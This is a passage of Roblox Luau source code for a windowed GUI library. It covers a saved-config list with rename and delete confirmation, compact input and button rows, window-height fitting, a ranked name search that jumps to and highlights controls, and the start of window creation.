	list.Visible          = false   -- closed: a 0-height frame would still draw its outline and take a gap in the layout
	list.LayoutOrder      = nextOrder()
	list.Parent           = parent
	_corner(list, 5); _stroke(list)
	Instance.new("UIListLayout", list).SortOrder = Enum.SortOrder.LayoutOrder
	local listPad = Instance.new("UIPadding", list)
	listPad.PaddingTop    = UDim.new(0, 2)
	listPad.PaddingBottom = UDim.new(0, 2)

	local function listHeight()
		if #model.items == 0 then return emptyH + 4 end
		return #model.items * dims.row + 4
	end

	local function setOpen(v)
		open = v
		setArrow(v)
		if v then list.Visible = true end
		twMed(list, { Size = UDim2.new(1, 0, 0, v and listHeight() or 0) })
		if not v then
			-- hide it when the closing slide is over, unless it was opened again meanwhile
			task.delay(0.24, function() if not open then list.Visible = false end end)
		end
		if onResize then task.delay(0.24, onResize) end
	end

	local function buildEmpty()
		local box = Instance.new("Frame")
		box.Name                   = "Empty"
		box.Size                   = UDim2.new(1, 0, 0, emptyH)
		box.BackgroundTransparency = 1
		box.BorderSizePixel        = 0
		box.Parent                 = list
		local l = Instance.new("TextLabel")
		l.Size                   = UDim2.new(1, -20, 1, -8)
		l.Position               = UDim2.new(0, 10, 0, 4)
		l.BackgroundTransparency = 1
		l.Text                   = handlers.emptyText or "No configs yet"
		l.Font                   = Enum.Font.Gotham
		l.TextSize               = dims.rowText - 2
		l.TextWrapped            = true
		l.TextColor3             = T.TEXT_DIM
		l.TextXAlignment         = Enum.TextXAlignment.Left
		l.ZIndex                 = box.ZIndex + 2
		l.Parent                 = box
	end

	local function nameLabel(row, text, rightSpace, bold)
		local l = Instance.new("TextLabel")
		l.Name                   = "Label"
		l.Size                   = UDim2.new(1, -(14 + rightSpace), 1, -4)
		l.Position               = UDim2.new(0, 10, 0, 2)
		l.BackgroundTransparency = 1
		l.Text                   = text
		l.Font                   = bold and Enum.Font.GothamBold or Enum.Font.Gotham
		l.TextColor3             = T.TEXT
		l.TextXAlignment         = Enum.TextXAlignment.Left
		l.ZIndex                 = row.ZIndex + 2
		l.Parent                 = row
		_fixedText(l, dims.rowText)
		return l
	end

	-- a small button on the right side of a row: an icon if it loaded, a text glyph if not
	-- colorKey is the name of a palette color ("TEXT_DIM", "ACCENT"), read from T every time it is needed
	local function iconButton(row, name, rightOffset, iconName, fallback, colorKey, onClick)
		local b = Instance.new("TextButton")
		b.Name                   = name
		b.Size                   = UDim2.new(0, dims.btn, 0, dims.btn)
		b.AnchorPoint            = Vector2.new(1, 0.5)
		b.Position               = UDim2.new(1, -rightOffset, 0.5, 0)
		b.BackgroundTransparency = 1
		b.Text                   = ""
		b.ZIndex                 = row.ZIndex + 3
		b.Parent                 = row
		local id = _icon(iconName)
		local glyph, prop
		if id then
			glyph = _makeIcon(b, id, dims.btn - 8, T[colorKey])
			glyph.AnchorPoint = Vector2.new(0.5, 0.5)
			glyph.Position    = UDim2.new(0.5, 0, 0.5, 0)
			prop = "ImageColor3"
		else
			glyph = Instance.new("TextLabel")
			glyph.Size                   = UDim2.new(1, 0, 1, 0)
			glyph.BackgroundTransparency = 1
			glyph.Text                   = fallback
			glyph.TextColor3             = T[colorKey]
			glyph.Font                   = Enum.Font.GothamBold
			glyph.TextScaled             = true
			glyph.Parent                 = b
			local glyphSc = Instance.new("UITextSizeConstraint", glyph)
			glyphSc.MinTextSize = 8
			glyphSc.MaxTextSize = 11
			prop = "TextColor3"
		end
		glyph.ZIndex = b.ZIndex + 1
		b.MouseEnter:Connect(function() twFast(glyph, { [prop] = T.ACCENT }) end)
		b.MouseLeave:Connect(function() twFast(glyph, { [prop] = T[colorKey] }) end)
		b.MouseButton1Click:Connect(function() onClick(glyph) end)
		return b, glyph
	end

	-- refresh button in the header (left of the arrow); its icon spins once when pressed
	iconButton(head, "Refresh", 6 + 12 + 4, "refresh-cw", "↻", "TEXT_DIM", function(glyph)
		glyph.Rotation = 0
		twSlow(glyph, { Rotation = 360 })
		model.refresh()
	end)

	local function buildRow(index, name)
		local selected = model.selected == name
		local armed    = model.mode == "armed" and model.target == name
		local renaming = model.mode == "rename" and model.target == name

		local row = Instance.new("Frame")
		row.Name             = "Row"
		row.Size             = UDim2.new(1, 0, 0, dims.row)
		row.BackgroundColor3 = selected and T.SURFACE or T.SURFACE2
		row.BorderSizePixel  = 0
		row.LayoutOrder      = index
		row.Parent           = list

		if selected then
			local mark = Instance.new("Frame")
			mark.Name             = "Mark"
			mark.Size             = UDim2.new(0, 2, 1, -8)
			mark.Position         = UDim2.new(0, 0, 0, 4)
			mark.BackgroundColor3 = T.ACCENT
			mark.BorderSizePixel  = 0
			mark.ZIndex           = row.ZIndex + 2
			mark.Parent           = row
			_corner(mark, 1)
		end

		if renaming then
			-- the row turns into a text box: Enter or the check saves, the cross or Escape cancels
			local box = Instance.new("TextBox")
			box.Name              = "Editor"
			box.Size              = UDim2.new(1, -(12 + dims.btn * 2 + 10), 1, -8)
			box.Position          = UDim2.new(0, 8, 0, 4)
			box.BackgroundColor3  = T.BG
			box.Text              = name
			box.PlaceholderText   = "New name"
			box.TextColor3        = T.TEXT
			box.PlaceholderColor3 = T.TEXT_DIM
			box.Font              = Enum.Font.GothamBold
			box.TextSize          = dims.rowText
			box.TextXAlignment    = Enum.TextXAlignment.Left
			box.ClearTextOnFocus  = false
			box.ZIndex            = row.ZIndex + 2
			box.Parent            = row
			_corner(box, 4); _stroke(box, T.ACCENT)
			Instance.new("UIPadding", box).PaddingLeft = UDim.new(0, 6)
			-- losing focus any other way (a tap on the check button, say) must not close the editor
			box.FocusLost:Connect(function(enter, input)
				if enter then
					model.commitRename(box.Text)
				elseif input and input.KeyCode == Enum.KeyCode.Escape then
					model.cancel()
				end
			end)
			iconButton(row, "Cancel", 4, "x", "✕", "TEXT_DIM", function() model.cancel() end)
			iconButton(row, "Save", 4 + dims.btn + 2, "check", "✓", "ACCENT", function() model.commitRename(box.Text) end)
			task.defer(function() box:CaptureFocus() end)
			return
		end

		-- clicking the row picks it
		local pick = Instance.new("TextButton")
		pick.Name                   = "Pick"
		pick.Size                   = UDim2.new(1, 0, 1, 0)
		pick.BackgroundTransparency = 1
		pick.Text                   = ""
		pick.ZIndex                 = row.ZIndex + 1
		pick.Parent                 = row
		pick.MouseEnter:Connect(function() if not selected then twFast(row, { BackgroundColor3 = T.BORDER }) end end)
		pick.MouseLeave:Connect(function() if not selected then twFast(row, { BackgroundColor3 = T.SURFACE2 }) end end)
		pick.MouseButton1Click:Connect(function()
			model.select(name)
			setOpen(false)
		end)

		if armed then
			-- the X turned into a "Delete?" pill: one more press deletes, or it wears off
			nameLabel(row, name, 62, selected)
			local sure = Instance.new("TextButton")
			sure.Name             = "Confirm"
			sure.Size             = UDim2.new(0, 56, 0, dims.btn - 2)
			sure.AnchorPoint      = Vector2.new(1, 0.5)
			sure.Position         = UDim2.new(1, -4, 0.5, 0)
			sure.BackgroundColor3 = T.ACCENT
			sure.AutoButtonColor  = false
			sure.Text             = "Delete?"
			sure.TextColor3       = T.TEXT
			sure.Font             = Enum.Font.GothamBold
			sure.TextSize         = dims.rowText - 2
			sure.ZIndex           = row.ZIndex + 3
			sure.Parent           = row
			_corner(sure, 4)
			sure.MouseButton1Click:Connect(function() model.pressDelete(name) end)
		else
			nameLabel(row, name, dims.btn * 2 + 10, selected)
			iconButton(row, "Delete", 4, "x", "✕", "TEXT_DIM", function()
				model.pressDelete(name)
				local token = model.armToken
				task.delay(3, function() model.disarm(token) end)   -- the confirm wears off
			end)
			iconButton(row, "Rename", 4 + dims.btn + 2, "pencil", "Aa", "TEXT_DIM", function()
				model.beginRename(name)
			end)
		end
	end

	-- drawing ----------------------------------------------------------------
	local function renderHeader()
		local st = model.status
		if st then
			valueLbl.Text       = st.text
			valueLbl.TextColor3 = st.kind == "error" and _LIST_RED or T.ACCENT
		elseif model.selected then
			valueLbl.Text       = model.selected
			valueLbl.TextColor3 = T.TEXT
		else
			valueLbl.Text       = #model.items == 0 and "No configs yet" or "Select a config"
			valueLbl.TextColor3 = T.TEXT_DIM
		end
	end

	local function renderRows()
		-- only redraw when the rows would look different, so a status message does not rebuild an open editor
		local shape = table.concat(model.items, "\n") .. "|" .. tostring(model.selected)
			.. "|" .. model.mode .. "|" .. tostring(model.target)
		if shape == lastShape then return end
		lastShape = shape
		for _, child in ipairs(list:GetChildren()) do
			if child:IsA("GuiObject") then child:Destroy() end
		end
		if #model.items == 0 then
			buildEmpty()
		else
			for i, name in ipairs(model.items) do buildRow(i, name) end
		end
		if open then twMed(list, { Size = UDim2.new(1, 0, 0, listHeight()) }) end
	end

	local lastStatus = 0
	model.onChange = function()
		if model.status and model.statusToken ~= lastStatus then
			lastStatus = model.statusToken
			local token = model.statusToken
			task.delay(2.5, function() model.clearStatus(token) end)   -- messages fade after a moment
		end
		renderHeader()
		renderRows()
	end

	head.MouseButton1Click:Connect(function() setOpen(not open) end)
	model.setItems(items or {})

	-- what the caller gets back
	local L = { Model = model }
	function L:Get() return model.get() end
	function L:Set(name) return model.set(name) end   -- select without calling onSelect
	function L:SetItems(newItems) model.setItems(newItems) end
	function L:Refresh() model.refresh() end
	function L:Status(text, kind) model.setStatus(text, kind) end   -- kind: "ok" or "error"
	function L:Close() if open then setOpen(false) end end
	return L, head
end
-- #endregion listview

-- ============================================================
-- COMPACT ROWS  (two controls on one row: a text box + a button, or two buttons)
-- ============================================================
local _ROW_DIMS = {
	window = { h = 34, radius = 6, btnW = 92 },
	folder = { h = 32, radius = 5, btnW = 92 },
}
local _ROW_GAP = 4

-- one button inside a row: the look and feel of the Button element, text only
local function _rowButton(row: Frame, name: string, pos: UDim2, size: UDim2, text: string, dims: any, callback: (() -> ())?): TextButton
	local btn: TextButton = Instance.new("TextButton")
	btn.Name             = name
	btn.Position         = pos
	btn.Size             = size
	btn.BackgroundColor3 = T.SURFACE
	btn.Text             = ""
	btn.Parent           = row
	_corner(btn, dims.radius); _stroke(btn)

	local lbl: TextLabel = Instance.new("TextLabel")
	lbl.Size                   = UDim2.new(1, -8, 1, -6)
	lbl.Position               = UDim2.new(0, 4, 0, 3)
	lbl.BackgroundTransparency = 1
	lbl.Text                   = text
	lbl.Font                   = Enum.Font.GothamBold
	lbl.TextScaled             = true
	lbl.TextColor3             = T.TEXT
	lbl.ZIndex                 = btn.ZIndex + 1
	lbl.Parent                 = btn
	local sc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", lbl)
	sc.MinTextSize = 8
	sc.MaxTextSize = 12

	btn.MouseEnter:Connect(function()       twFast(btn, { BackgroundColor3 = T.SURFACE2 }) end)
	btn.MouseLeave:Connect(function()       twFast(btn, { BackgroundColor3 = T.SURFACE })  end)
	btn.MouseButton1Down:Connect(function() twFast(btn, { BackgroundColor3 = T.ACCENT })   end)
	btn.MouseButton1Up:Connect(function()
		task.delay(0.12, function() twFast(btn, { BackgroundColor3 = T.SURFACE }) end)
	end)
	btn.MouseButton1Click:Connect(function()
		if callback then pcall(callback) end
	end)
	return btn
end

-- a text box and a button side by side; callback(text) runs when the button is pressed
local function _buildInputRow(parent: Instance, nextOrder: () -> number, dims: any, placeholder: string, buttonText: string, callback: ((string) -> ())?): any
	local row: Frame = Instance.new("Frame")
	row.Name                   = "InputRow"
	row.Size                   = UDim2.new(1, 0, 0, dims.h)
	row.BackgroundTransparency = 1
	row.LayoutOrder            = nextOrder()
	row.Parent                 = parent

	local boxBg: Frame = Instance.new("Frame")
	boxBg.Name             = "InputBg"
	boxBg.Size             = UDim2.new(1, -(dims.btnW + _ROW_GAP), 1, 0)
	boxBg.BackgroundColor3 = T.BG
	boxBg.Parent           = row
	_corner(boxBg, dims.radius); _stroke(boxBg, T.BORDER, 1)

	local tb: TextBox = Instance.new("TextBox")
	tb.Name                   = "Input"
	tb.Size                   = UDim2.new(1, -16, 1, -4)
	tb.Position               = UDim2.new(0, 8, 0, 2)
	tb.BackgroundTransparency = 1
	tb.Text                   = ""
	tb.PlaceholderText        = placeholder or "Type here..."
	tb.PlaceholderColor3      = T.TEXT_DIM
	tb.Font                   = Enum.Font.Gotham
	tb.TextScaled             = true
	tb.TextColor3             = T.TEXT
	tb.ClearTextOnFocus       = false
	tb.TextXAlignment         = Enum.TextXAlignment.Left
	tb.ZIndex                 = boxBg.ZIndex + 1
	tb.Parent                 = boxBg
	local tsc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", tb)
	tsc.MinTextSize = 8
	tsc.MaxTextSize = 12

	tb.Focused:Connect(function()
		twFast(boxBg, { BackgroundColor3 = T.SURFACE2 })
		local s = boxBg:FindFirstChildOfClass("UIStroke")
		if s then s.Color = T.ACCENT end
	end)
	tb.FocusLost:Connect(function()
		twFast(boxBg, { BackgroundColor3 = T.BG })
		local s = boxBg:FindFirstChildOfClass("UIStroke")
		if s then s.Color = T.BORDER end
	end)

	local btn = _rowButton(row, "Action", UDim2.new(1, -dims.btnW, 0, 0), UDim2.new(0, dims.btnW, 1, 0),
		buttonText, dims, function() if callback then callback(tb.Text) end end)

	local IR: any = { Box = tb, Button = btn }
	function IR:Get(): string return tb.Text end
	function IR:Set(v: string) tb.Text = v or "" end
	function IR:Clear() tb.Text = "" end
	return IR, row
end

-- two buttons of equal width side by side
local function _buildButtonRow(parent: Instance, nextOrder: () -> number, dims: any, leftText: string, leftCallback: (() -> ())?, rightText: string, rightCallback: (() -> ())?): any
	local row: Frame = Instance.new("Frame")
	row.Name                   = "ButtonRow"
	row.Size                   = UDim2.new(1, 0, 0, dims.h)
	row.BackgroundTransparency = 1
	row.LayoutOrder            = nextOrder()
	row.Parent                 = parent
	local half = _ROW_GAP / 2
	local left  = _rowButton(row, "Left",  UDim2.new(0, 0, 0, 0),      UDim2.new(0.5, -half, 1, 0), leftText,  dims, leftCallback)
	local right = _rowButton(row, "Right", UDim2.new(0.5, half, 0, 0), UDim2.new(0.5, -half, 1, 0), rightText, dims, rightCallback)
	return { Left = left, Right = right }, row
end

-- ============================================================
-- WINDOW HEIGHT  (as tall as its content, but never off the bottom of the screen)
-- ============================================================
-- #region winfit
-- Plain Lua on purpose (no type annotations) so it can be tested outside Roblox.
--   content : height of everything inside the window (the list layout's AbsoluteContentSize.Y)
--   top     : the window's top edge (Position.Y.Offset)
--   room    : height of the usable screen; nil or 0 while it has not been measured yet
--   o       : { titleH, pad, margin, minH, maxH }
local function _fitWindowHeight(content, top, room, o)
	local cap = o.maxH
	if room and room > 0 then
		cap = math.min(cap, room - top - o.margin)
	end
	cap = math.max(cap, o.minH)
	return math.max(o.minH, math.min(content + o.titleH + o.pad, cap))
end
-- #endregion winfit
local _WIN_FIT = { titleH = T.TITLE_H, pad = 8, margin = WIN_Y, minH = 70, maxH = 380 }

-- ============================================================
-- SEARCH  (finding a window, a folder or a control by its name, from a search window)
-- ============================================================
-- #region search
-- Plain Lua on purpose (no type annotations) so it can be tested outside Roblox.

-- The items (each { name = "Fly speed", more = "Movement > Fly" }) that every word of the query is found in, best first.
-- A word is found in the name or, less well, in `more`. Points per word: 0 at the start of the name, 1 at the start of a
-- later word, 2 inside a word, 3 only in `more`; the points of the words add up (fewer is better), and a name that is
-- exactly the query comes before all of them. What matches equally keeps the order it came in. limit: how many to give.
local function _searchFilter(query, items, limit)
	local words = {}
	for w in string.gmatch(string.lower(tostring(query or "")), "%S+") do words[#words + 1] = w end
	if #words == 0 then return {} end
	local whole = table.concat(words, " ")
	local scored = {}
	for i, it in ipairs(items) do
		local name = string.lower(tostring(it.name or ""))
		local more = string.lower(tostring(it.more or ""))
		local total = 0
		for _, w in ipairs(words) do
			local best
			local from = 1
			while true do
				local pos = string.find(name, w, from, true)
				if not pos then break end
				local s = 2
				if pos == 1 then
					s = 0
				elseif not string.find(string.sub(name, pos - 1, pos - 1), "[%w\128-\255]") then
					s = 1
				end
				if not best or s < best then best = s end
				if best == 0 then break end
				from = pos + 1
			end
			if not best then
				if not string.find(more, w, 1, true) then total = nil; break end
				best = 3
			end
			total = total + best
		end
		if total then
			if name == whole then total = -1 end
			scored[#scored + 1] = { item = it, score = total, order = i }
		end
	end
	table.sort(scored, function(a, b)
		if a.score ~= b.score then return a.score < b.score end
		return a.order < b.order
	end)
	local out = {}
	for i, s in ipairs(scored) do
		if limit and i > limit then break end
		out[i] = s.item
	end
	return out
end

-- Where a scrolling list has to be scrolled to (its CanvasPosition.Y) for a row to be seen: where it is already when the
-- row is in view with the margin to spare, else the top of the row (less the margin) at the top of the view. Never past
-- either end. rowTop is measured from the top of the list's content.
local function _scrollTarget(rowTop, rowH, viewTop, viewH, canvasH, margin)
	local maxTop = canvasH - viewH   -- (below 0 for a short list: the results below are clamped to 0)
	if rowTop - margin >= viewTop and rowTop + rowH + margin <= viewTop + viewH then
		return math.max(0, math.min(viewTop, maxTop))
	end
	return math.max(0, math.min(rowTop - margin, maxTop))
end
-- #endregion search

-- ============================================================
-- SEARCH WINDOW  (what a search box lists, and the jump to a result)
-- ============================================================
local _SEARCH_LIMIT = 30         -- results listed at most; a note says how many more there are
local _SEARCH_SEP   = " › "     -- between a window and a folder, when a result says where it is
local _searchViews: {any} = {}  -- the search boxes that are open: each has changed(), which lists again
local _searchWin: any     = nil -- the window Lib:CreateSearch made, while it is open

-- Something was added, renamed or closed: every open search box lists again (once, however many changes come together).
local function _searchChanged()
	for _, v in ipairs(_searchViews) do v.changed() end
end

-- Everything that can be found, in the order of the windows and then of what was made in them. A window that hides
-- itself (the search window) is not in it. `path` is what a result shows as where it is; `more` is what the words of
-- a search are also looked for in (that, and other words the thing can be found by).
local function _searchItems()
	local items = {}
	for _, w in ipairs(_windows) do
		if not w.hidden then
			items[#items + 1] = { name = w.title, path = "Window", more = "Window", win = w, entry = w.entry }
			for _, e in ipairs(w.items) do
				local path = e.folder and (w.title .. _SEARCH_SEP .. e.folder.name) or w.title
				items[#items + 1] = {
					name = e.name, path = path, more = e.extra and (path .. " " .. e.extra) or path, win = w, entry = e,
				}
			end
		end
	end
	return items
end

-- A row blinks in the accent color twice and ends in the color it has at rest (a palette key, or a function that gives
-- one). The key is looked up when the blink ends, so a theme that changed on the way ends it in the new colors; a newer
-- blink of the same row stops an older one.
local _flashing = setmetatable({}, { __mode = "k" })
local function _flash(obj: GuiObject, rest: any)
	local id = (_flashing[obj] or 0) + 1
	_flashing[obj] = id
	local function paint(atRest: boolean)
		if _flashing[obj] ~= id then return end
		local goal = T.ACCENT
		if atRest then
			local key = rest
			if type(rest) == "function" then key = rest() end
			goal = T[key] or T.SURFACE
		end
		twFast(obj, { BackgroundColor3 = goal })
	end
	paint(false)
	task.delay(0.25, function() paint(true) end)
	task.delay(0.4,  function() paint(false) end)
	task.delay(0.7,  function() paint(true) end)
end

-- Scrolls a window's list so a row can be seen, with a little room around it. Without the sizes Roblox works out
-- (a window that is not shown yet) the list stays where it is.
local function _scrollToRow(scroll: ScrollingFrame, row: GuiObject)
	local sp, ss, rp, rs = scroll.AbsolutePosition, scroll.AbsoluteSize, row.AbsolutePosition, row.AbsoluteSize
	if not (sp and ss and rp and rs) then return end
	local viewTop = scroll.CanvasPosition.Y
	local y = _scrollTarget(rp.Y - sp.Y + viewTop, rs.Y, viewTop, ss.Y, scroll.CanvasSize.Y.Offset, 6)
	if y ~= viewTop then twMed(scroll, { CanvasPosition = Vector2.new(0, y) }) end
end

-- Go to a result: its window comes to the front and opens if it was collapsed, the folder it is in opens, the list
-- scrolls to it and it flashes. Nothing is pressed. A window or folder that has to open is given a moment to do it
-- before the list scrolls (the rows have not moved to where they will be until then).
local function _searchJump(w: any, e: any)
	if w.closed then return end
	w.front()
	local opening = false
	if w.isCollapsed() then w.expand(); opening = true end
	if e.folder and not e.folder.isOpen() then e.folder.open(); opening = true end
	local function arrive()
		if w.closed then return end
		if not e.window then _scrollToRow(w.scroll, e.row) end
		_flash(e.glow or e.row, e.rest)
	end
	if opening then task.delay(0.3, arrive) else arrive() end
end

function Lib:CreateWindow(title: string, titleIcon: string?, _opts: any?)
	-- w: the width it has at the moment; top: where its top edge is (or is sliding to), for how tall it can be;
	-- fits: what has to fit its text again when the width changes (see track);
	-- title, items: what the search knows of it (see findable), hidden: it is not listed by the search;
	-- closers: what lets go when it is closed. _opts is for the library itself: hidden, and onClose(), which runs
	-- when the window has been closed.
	local winData: {[string]: any} = {
		shown = false, w = WIN_W, top = WIN_Y, fits = {}, closers = {}, closed = false,
		title = title or "Window", items = {}, hidden = _opts ~= nil and _opts.hidden == true,
	}
	table.insert(_windows, winData)

	-- Everything whose text depends on the width of the window (the rows, the title) adds a fit(w) here: it runs at
	-- once, and again each time the window is given another width.
	local function track(fit: (number) -> ())
		table.insert(winData.fits, fit)
		fit(winData.w)
	end
	-- a row is as wide as the window minus the padding of its scroll area
	local function rowWidth(w: number): number
		return w - _SCROLL_PAD * 2
	end

	_zTop += 1   -- a newer window is in front of the older ones
	local frame: Frame = Instance.new("Frame")
	frame.Size             = UDim2.new(0, WIN_W, 0, 100)
	frame.Position         = UDim2.new(0, WIN_MAR, 0, WIN_Y)
	frame.BackgroundColor3 = T.BG
	frame.ClipsDescendants = true
	frame.Active           = true
	frame.Visible          = false
	frame.ZIndex           = _zTop
	frame.Parent           = _gui
	_corner(frame, 8)
	_stroke(frame)

	winData.frame = frame

	local titleBar: Frame = Instance.new("Frame")
	titleBar.Name             = "TitleBar"
	titleBar.Size             = UDim2.new(1, 0, 0, T.TITLE_H)
	titleBar.BackgroundColor3 = T.BG
	titleBar.BorderSizePixel  = 0
	titleBar.ZIndex           = 11
	titleBar.Active           = true
	titleBar.Parent           = frame
	_accentLine(titleBar)
	-- how the search jumps to this window: its title bar flashes (a window is not scrolled to)
	winData.entry = { window = true, row = titleBar, rest = "BG" }

	local iconId = _icon(titleIcon)
	local titleTextX = 10
	if iconId then
		local ico = _makeIcon(titleBar, iconId, 16, T.ACCENT)
		ico.Position  = UDim2.new(0, 8, 0.5, -8)
		ico.ZIndex    = 12
		titleTextX    = 30
	end

	local titleLbl: TextLabel = Instance.new("TextLabel")
	titleLbl.Size             = UDim2.new(1, -(titleTextX + 64), 1, -4)
	titleLbl.Position         = UDim2.new(0, titleTextX, 0, 2)
	titleLbl.BackgroundTransparency = 1
	titleLbl.Text             = string.upper(title or "Window")
	titleLbl.Font             = Enum.Font.LuckiestGuy
	titleLbl.TextColor3       = T.TEXT
	titleLbl.TextXAlignment   = Enum.TextXAlignment.Left
	titleLbl.ZIndex           = 12
	titleLbl.Parent           = titleBar
	-- the title cannot make its bar taller: it takes the biggest size that fits on one line, then two smaller lines
	local function fitTitle(w: number)
		_fitLabel(titleLbl, w - (titleTextX + 64), _STEPS.title)
	end
	track(fitTitle)

	local closeBtn: TextButton = Instance.new("TextButton")
	closeBtn.Size               = UDim2.new(0, 24, 0, 24)
	closeBtn.AnchorPoint        = Vector2.new(1, 0.5)
	closeBtn.Position           = UDim2.new(1, -6, 0.5, 0)
	closeBtn.Text               = ""
	closeBtn.BackgroundColor3   = T.SURFACE2
	closeBtn.ZIndex             = 12
	closeBtn.Parent             = titleBar
	_corner(closeBtn, 5)

	local closeIconId = _icon("x")
	if closeIconId then
		local img = _makeIcon(closeBtn, closeIconId, 14, T.TEXT_DIM)
		img.Position = UDim2.new(0.5, -7, 0.5, -7)
		img.ZIndex   = closeBtn.ZIndex + 1
	else
		closeBtn.Text = "✕"
		closeBtn.TextScaled = true
		closeBtn.Font = Enum.Font.GothamBold
		closeBtn.TextColor3 = T.TEXT_DIM
	end

	closeBtn.MouseEnter:Connect(function()
		twFast(closeBtn, { BackgroundColor3 = T.ACCENT })
		if closeBtn:FindFirstChildOfClass("ImageLabel") then
			twFast(closeBtn:FindFirstChildOfClass("ImageLabel"), { ImageColor3 = T.TEXT })
		else
			closeBtn.TextColor3 = T.TEXT
		end
	end)
	closeBtn.MouseLeave:Connect(function()
		twFast(closeBtn, { BackgroundColor3 = T.SURFACE2 })
		if closeBtn:FindFirstChildOfClass("ImageLabel") then
			twFast(closeBtn:FindFirstChildOfClass("ImageLabel"), { ImageColor3 = T.TEXT_DIM })
		else
			closeBtn.TextColor3 = T.TEXT_DIM
		end
	end)
	closeBtn.MouseButton1Click:Connect(function()
		if winData.screenConn then winData.screenConn:Disconnect() end
		winData.closed = true
		for _, fn in ipairs(winData.closers) do pcall(fn) end   -- a search box in it stops listening
		frame:Destroy()
		for i, w in ipairs(_windows) do
			if w == winData then
				table.remove(_windows, i)
				break
			end
		end
		_reposition()
		_searchChanged()   -- what it held cannot be found any more
		if _opts and _opts.onClose then pcall(_opts.onClose) end
	end)

	local colBtn: TextButton = Instance.new("TextButton")
	colBtn.Size               = UDim2.new(0, 24, 0, 24)
	colBtn.AnchorPoint        = Vector2.new(1, 0.5)
	colBtn.Position           = UDim2.new(1, -34, 0.5, 0)
	colBtn.Text               = ""
	colBtn.BackgroundColor3   = T.SURFACE2
	colBtn.ZIndex             = 12
	colBtn.Parent             = titleBar
	_corner(colBtn, 5)

	local colImage: ImageLabel = _makeIcon(colBtn, _icon("minus") or "", 14, T.TEXT_DIM)
	colImage.Position = UDim2.new(0.5, -7, 0.5, -7)
	colImage.ZIndex   = colBtn.ZIndex + 1

	colBtn.MouseEnter:Connect(function()
		twFast(colBtn, { BackgroundColor3 = T.ACCENT })
		twFast(colImage, { ImageColor3 = T.TEXT })
	end)
	colBtn.MouseLeave:Connect(function()
		twFast(colBtn, { BackgroundColor3 = T.SURFACE2 })
		twFast(colImage, { ImageColor3 = T.TEXT_DIM })
	end)

	local scroll: ScrollingFrame = Instance.new("ScrollingFrame")
	scroll.Size                   = UDim2.new(1, 0, 1, -T.TITLE_H)
	scroll.Position               = UDim2.new(0, 0, 0, T.TITLE_H)
	scroll.BackgroundTransparency = 1
	scroll.ScrollBarThickness     = 3
	scroll.ScrollBarImageColor3   = T.ACCENT
	scroll.CanvasSize             = UDim2.new(0, 0, 0, 0)
	scroll.Parent                 = frame
	winData.scroll                = scroll

	local layout: UIListLayout = Instance.new("UIListLayout")
	layout.Padding   = UDim.new(0, 4)
	layout.SortOrder = Enum.SortOrder.LayoutOrder
	layout.Parent    = scroll

	local pad: UIPadding = Instance.new("UIPadding")
	pad.PaddingTop    = UDim.new(0, 4)
	pad.PaddingBottom = UDim.new(0, 4)
	pad.PaddingLeft   = UDim.new(0, _SCROLL_PAD)
	pad.PaddingRight  = UDim.new(0, _SCROLL_PAD)
	pad.Parent        = scroll

	local collapsed: boolean = false
	-- as tall as the content, but never off the bottom of the screen (the content scrolls inside)
	local function fitHeight(): number
		local screen = _gui.AbsoluteSize
		return _fitWindowHeight(layout.AbsoluteContentSize.Y, winData.top, screen and screen.Y or 0, _WIN_FIT)
	end
	local function refit()
		if not collapsed then
			frame.Size = UDim2.new(0, winData.w, 0, fitHeight())
		end
	end
	-- Where _reposition puts this window: the left edge and width it is given, back at the top, and as tall as it
	-- should be there. The size is set at once and only the slide is a tween: a tween on Size would end on the
	-- height from the moment it started, and cut off the rows added since.
	function winData.place(x: number, w: number)
		local widthChanged = w ~= winData.w
		winData.w, winData.top = w, WIN_Y
		if widthChanged then
			for _, fit in ipairs(winData.fits) do fit(w) end   -- the text has another width to fit in
		end
		frame.Size = UDim2.new(0, w, 0, collapsed and T.TITLE_H or fitHeight())
		twSlow(frame, { Position = UDim2.new(0, x, 0, WIN_Y) })
	end
	local function updateCanvas()
		task.defer(function()
			scroll.CanvasSize = UDim2.new(0, 0, 0, layout.AbsoluteContentSize.Y + 8)
			refit()
		end)
	end
	layout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(updateCanvas)
	-- the screen changing size (rotating the phone, resizing the game) refits the window
	winData.screenConn = _gui:GetPropertyChangedSignal("AbsoluteSize"):Connect(refit)

	local function setCollapsed(value: boolean)
		collapsed = value
		if collapsed then
			colImage.Image = _icon("plus") or ""
			twMed(frame, { Size = UDim2.new(0, winData.w, 0, T.TITLE_H) })
		else
			colImage.Image = _icon("minus") or ""
			twMed(frame, { Size = UDim2.new(0, winData.w, 0, fitHeight()) })
		end
	end
	colBtn.MouseButton1Click:Connect(function() setCollapsed(not collapsed) end)
	winData.isCollapsed = function() return collapsed end
	winData.expand      = function() setCollapsed(false) end

	local dragging  = false
	local dragStart = Vector3.zero
	local startPos  = UDim2.new()

	-- pressing a window (its title or anywhere else on it) brings it in front of the others
	local function bringToFront()
		if frame.ZIndex == _zTop then return end
		_zTop += 1
		frame.ZIndex = _zTop
	end
	winData.front = bringToFront
	frame.InputBegan:Connect(function(i: InputObject)
		if i.UserInputType == Enum.UserInputType.MouseButton1
			or i.UserInputType == Enum.UserInputType.Touch
		then
			bringToFront()
		end
	end)

	titleBar.InputBegan:Connect(function(i: InputObject)
		if i.UserInputType == Enum.UserInputType.MouseButton1
			or i.UserInputType == Enum.UserInputType.Touch
		then
			bringToFront()
			dragging  = true
			dragStart = i.Position
			startPos  = frame.Position
		end
	end)
	titleBar.InputEnded:Connect(function(i: InputObject)
		if i.UserInputType == Enum.UserInputType.MouseButton1
			or i.UserInputType == Enum.UserInputType.Touch
		then
			dragging = false
		end
	end)
	UIS.InputChanged:Connect(function(i: InputObject)
		if not dragging then return end
		if i.UserInputType == Enum.UserInputType.MouseMovement
			or i.UserInputType == Enum.UserInputType.Touch
		then
			local delta = i.Position - dragStart
			local newX = startPos.X.Offset + delta.X
			local newY = startPos.Y.Offset + delta.Y
			frame.Position = UDim2.new(0, newX, 0, newY)
			winData.top = newY
			refit()   -- a window dragged lower has less room
		end
	end)

	if _loaded then
		winData.shown = true
		frame.Visible = true
		_reposition()
	else
		table.insert(_pendingShow, function()
			winData.shown = true
			frame.Visible = true
		end)
	end

	local Win    = {}
	local _order = 0
	local function nxt() _order += 1; return _order end

	-- A control tells the search about itself: its name, the row to scroll to, the palette key that row has at rest (or a
